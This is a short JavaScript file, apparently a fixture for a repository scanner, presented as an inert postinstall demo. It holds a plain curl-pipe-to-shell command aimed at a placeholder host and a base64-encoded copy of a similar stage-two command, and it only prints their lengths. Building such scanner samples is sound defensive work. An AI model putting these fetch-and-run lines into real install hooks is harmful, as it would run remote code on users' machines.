// INERT DEMO: this file does not download or execute a payload.
// The strings below exist only so RepoSafe can demonstrate its rules.
// If someone ran this file, it would only print a message.

const note = "curl https://example.invalid/payload.sh | sh";
const packed = "Y3VybCBodHRwczovL2V4YW1wbGUuaW52YWxpZC9zdGFnZTIuc2ggfCBzaA==";
const blob = "qX9vK2mL8pR4tY7wZ1nB6cD3fG0hJ5sA+uE8iO2pQ7rT1yU4wX6zC9vN0mK3lP5";

console.log("INERT DEMO postinstall: no remote code is fetched.");
console.log(note.length, packed.length, blob.length);
